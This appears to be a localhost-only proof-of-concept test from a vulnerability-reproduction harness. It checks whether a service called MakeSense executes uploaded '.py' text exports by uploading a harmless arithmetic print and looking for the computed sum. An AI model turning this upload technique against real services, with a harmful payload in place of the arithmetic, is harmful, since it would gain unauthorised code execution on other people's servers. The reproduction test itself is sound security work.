"""MakeSense: a `.py` text export is executed when it is fetched (the printed sum
appears only if the code ran; the stored text holds the two addends).

Single-target three-state PoC: argv[1] is the base URL (127.0.0.1 only). Prints
reproduced (exit 0), not_reproduced (exit 1) or inconclusive (exit 2).
"""
import json
import secrets
import sys
import urllib.error
import urllib.request


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else ""


def call(method, path, user=None, body=None):
    """(status, parsed JSON or text, headers) of one request to BASE; raises OSError
    when the service does not answer."""
    data = None if body is None else json.dumps(body).encode()
    headers = {"Content-Type": "application/json"} if data is not None else {}
    if user:
        headers["Authorization"] = "Bearer tok_" + user
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        with _OPENER.open(req, timeout=10) as resp:
            status, raw, hdrs = resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        status, raw, hdrs = exc.code, exc.read(), exc.headers
    text = raw.decode("utf-8", "replace")
    try:
        return status, json.loads(text), hdrs
    except ValueError:
        return status, text, hdrs


def attack():
    a, b = secrets.randbelow(10**9) + 10**9, secrets.randbelow(10**9) + 10**9
    s, body, _ = call("POST", "/exports", "alice",
                      {"filename": "proof.py", "recognized_text": f"print({a} + {b})\n"})
    if s != 200:
        return False
    s, body, _ = call("GET", body["url"], "alice")
    return s == 200 and str(a + b) in json.dumps(body)


def verdict(word):
    print(word)
    sys.exit({"reproduced": 0, "not_reproduced": 1, "inconclusive": 2}[word])


def main():
    if not BASE.startswith("http://127.0.0.1:"):
        verdict("inconclusive")
    try:
        reproduced = attack()
    except (OSError, ValueError, KeyError, TypeError):
        verdict("inconclusive")
    verdict("reproduced" if reproduced else "not_reproduced")


main()
